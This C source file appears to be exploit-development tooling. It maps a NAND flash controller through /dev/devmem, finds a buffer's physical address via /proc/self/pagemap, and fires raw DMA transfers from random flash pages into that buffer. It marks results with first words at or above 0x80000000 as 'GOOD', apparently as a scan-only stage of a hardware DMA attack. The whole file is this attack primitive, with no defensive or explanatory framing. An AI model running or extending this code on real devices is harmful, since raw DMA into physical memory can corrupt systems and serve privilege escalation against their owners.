#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <errno.h>
#include <stdint.h>

#include "nand.h"

static inline void nfc_writel(unsigned int val, volatile unsigned int *addr)
{
	*addr = val;
}

static inline unsigned int nfc_readl(volatile unsigned int *addr)
{
	return *addr;
}

static inline void nfc_writel_flush(unsigned int val, volatile void *addr)
{
	nfc_writel(val, (volatile unsigned int *)addr);
	(void)nfc_readl((volatile unsigned int *)addr);
}

static inline void nfc_write_indirect(volatile struct nfc_mem_regs *pm,
				      unsigned int addr, unsigned int val)
{
	nfc_writel(addr, &pm->cmd);
	nfc_writel(val, &pm->io);
}

static unsigned long virt_to_phys_user(void *vaddr)
{
	int fd;
	unsigned long long pagemap_entry;
	unsigned long offset, phys;

	fd = open("/proc/self/pagemap", O_RDONLY);
	if (fd < 0) return 0;
	offset = ((unsigned long)vaddr / 4096) * 8;
	if (lseek(fd, offset, SEEK_SET) != (off_t)offset) { close(fd); return 0; }
	if (read(fd, &pagemap_entry, 8) != 8) { close(fd); return 0; }
	close(fd);
	if (!(pagemap_entry & (1ULL << 63))) return 0;
	phys = (unsigned long)(pagemap_entry & 0x7FFFFFFFFFFFFFULL) * 4096;
	phys += (unsigned long)vaddr & 0xFFF;
	return phys;
}

static int fire_dma(volatile struct nfc_mem_regs *mem_regs,
		    volatile struct nfc_regs *regs,
		    unsigned long dest_phys, unsigned int pageno)
{
	unsigned int irq_en, irq_sts, stale_only;
	int mode, polls;

	irq_en = nfc_readl(&regs->irq[0].en);
	irq_sts = nfc_readl(&regs->irq[0].sts);
	stale_only = irq_sts & ~irq_en;
	if (stale_only)
		nfc_writel_flush(stale_only, &regs->irq[0].sts);

	nfc_writel_flush(1, &regs->dma_en);

	mode = CMD_MODE_10 | (0 << 24);
	nfc_write_indirect(mem_regs, mode | pageno, 0x2000 | 1);
	nfc_write_indirect(mem_regs, mode | ((unsigned short)(dest_phys >> 16) << 8), 0x2200);
	nfc_write_indirect(mem_regs, mode | ((unsigned short)dest_phys << 8), 0x2300);
	nfc_write_indirect(mem_regs, mode | 0x14000, 0x2400);

	polls = 0;
	while (polls < 500000) {
		irq_sts = nfc_readl(&regs->irq[0].sts);
		if (irq_sts & IRQ_STS_DMA_DONE) {
			nfc_writel_flush(IRQ_STS_DMA_DONE, &regs->irq[0].sts);
			nfc_writel_flush(0, &regs->dma_en);
			return 1;
		}
		polls++;
	}
	nfc_writel_flush(0, &regs->dma_en);
	return 0;
}

int main(void)
{
	int fd;
	void *page;
	volatile struct nfc_mem_regs *mem_regs;
	volatile struct nfc_regs *regs;
	unsigned char *scan_buf;
	unsigned long scan_phys;

	mlockall(MCL_CURRENT | MCL_FUTURE);
	printf("[D] sleeping 15s...\n"); fflush(stdout);
	sleep(15);

	fd = open("/dev/devmem", O_RDWR | O_SYNC);
	if (fd < 0) { printf("[-] devmem: %s\n", strerror(errno)); return 1; }

	page = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, NAND_MEM_REGS);
	if (page == MAP_FAILED) { printf("[-] mmap mem_regs: %s\n", strerror(errno)); return 1; }
	mem_regs = (volatile struct nfc_mem_regs *)page;

	page = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, NAND_REGS);
	if (page == MAP_FAILED) { printf("[-] mmap regs: %s\n", strerror(errno)); return 1; }
	regs = (volatile struct nfc_regs *)page;

	scan_buf = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
		MAP_PRIVATE | MAP_ANONYMOUS | MAP_LOCKED, -1, 0);
	if (scan_buf == MAP_FAILED) { printf("[-] scan buf: %s\n", strerror(errno)); return 1; }
	memset(scan_buf, 0, 4096);

	scan_phys = virt_to_phys_user(scan_buf);
	if (!scan_phys) { printf("[-] pagemap failed\n"); return 1; }

	printf("[D] irq[0].en=0x%04x sts=0x%04x\n",
	       nfc_readl(&regs->irq[0].en), nfc_readl(&regs->irq[0].sts));
	printf("[D] scan buf phys=0x%08lx\n", scan_phys);
	fflush(stdout);

	/* Scan 50 random pages, report all with first word >= 0x80000000 */
	int good = 0, total = 0, dma_ok = 0;
	srand(getpid());

	int i;
	for (i = 0; i < 50; i++) {
		unsigned int pg = rand() % 0x10000;
		int ok = fire_dma(mem_regs, regs, scan_phys, pg);
		total++;
		if (!ok) {
			printf("[D] page 0x%04x: DMA timeout\n", pg);
			fflush(stdout);
			continue;
		}
		dma_ok++;

		unsigned long w;
		memcpy(&w, scan_buf, 4);
		if (w >= 0x80000000) {
			printf("[+] page 0x%04x: 0x%08lx GOOD\n", pg, w);
			good++;
		} else {
			printf("[ ] page 0x%04x: 0x%08lx\n", pg, w);
		}
		fflush(stdout);
	}

	printf("\n[*] Scanned %d pages, %d DMA ok, %d good (%.0f%%)\n",
	       total, dma_ok, good, dma_ok ? 100.0*good/dma_ok : 0);
	printf("[*] Box survived scan-only test!\n");
	fflush(stdout);

	munmap((void *)mem_regs, 4096);
	munmap((void *)regs, 4096);
	munmap(scan_buf, 4096);
	close(fd);
	return 0;
}
